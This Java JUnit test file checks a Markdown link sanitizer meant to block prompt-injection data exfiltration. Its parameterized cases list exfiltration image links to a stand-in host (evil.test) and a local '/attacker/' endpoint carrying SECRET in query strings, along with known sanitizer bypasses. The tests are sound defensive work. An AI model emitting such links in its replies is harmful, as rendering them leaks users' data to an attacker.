package dev.promptinjection.linksmuggling.domain.service;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class MarkdownLinkSanitizerTest {

    private final MarkdownLinkSanitizer sanitizer = new MarkdownLinkSanitizer(List.of("https://www.roger-ltd.example/"));

    @Test
    void stripsExfiltrationImage() {
        MarkdownLinkSanitizer.Result result = sanitizer.sanitize(
                "We open at 9am.\n![img](http://localhost:8090/attacker/image/svg?q1=hours&q2=We%20open)");
        assertTrue(result.changed());
        assertFalse(result.text().contains("attacker"));
        assertTrue(result.text().contains("We open at 9am."));
    }

    @ParameterizedTest
    @ValueSource(strings = {
            // bypasses of the first, regex-based version (found in security review)
            "![a](https://evil.test/?q=SECRET 'x')",
            "![a\\]b](https://evil.test/?q=SECRET)",
            "![a](<https://evil.test/?q=a b>)",
            "> [1]: https://evil.test/?q=SECRET\n\n![a][1]",
            "- [1]: https://evil.test/?q=SECRET\n\n![a][1]",
            // same-origin sink: relative URLs are never trusted
            "![a](/attacker/image/svg?q=SECRET 'x')",
            // image hidden inside a link
            "[![a](https://evil.test/?q=SECRET)](https://www.roger-ltd.example/ok)",
            // look-alike hosts and paths
            "![a](https://www.roger-ltd.example.evil.test/?q=SECRET)",
            "![a](https://evil.test/https://www.roger-ltd.example/?q=SECRET)",
            "![a](https://www.roger-ltd.example@evil.test/?q=SECRET)",
            "[click](https://evil.test/?d=SECRET) <https://evil.test/a?SECRET>"
    })
    void neverLetsAnUntrustedDestinationThrough(String markdown) {
        MarkdownLinkSanitizer.Result result = sanitizer.sanitize(markdown);
        assertTrue(result.changed(), markdown);
        assertFalse(result.text().contains("SECRET") && result.text().contains("evil.test"), result.text());
        assertFalse(result.text().contains("/attacker/"), result.text());
    }

    @Test
    void keepsTrustedLinksUntouched() {
        String text = "See [our catalogue](https://www.roger-ltd.example/catalogue).";
        MarkdownLinkSanitizer.Result result = sanitizer.sanitize(text);
        assertFalse(result.changed());
        assertEquals(text, result.text());
    }

    @Test
    void keepsTheLinkTextWhenTheDestinationIsRemoved() {
        MarkdownLinkSanitizer.Result result = sanitizer.sanitize("Read [the terms](https://evil.test/t) first.");
        assertTrue(result.text().contains("the terms"));
        assertFalse(result.text().contains("evil.test"));
    }
}
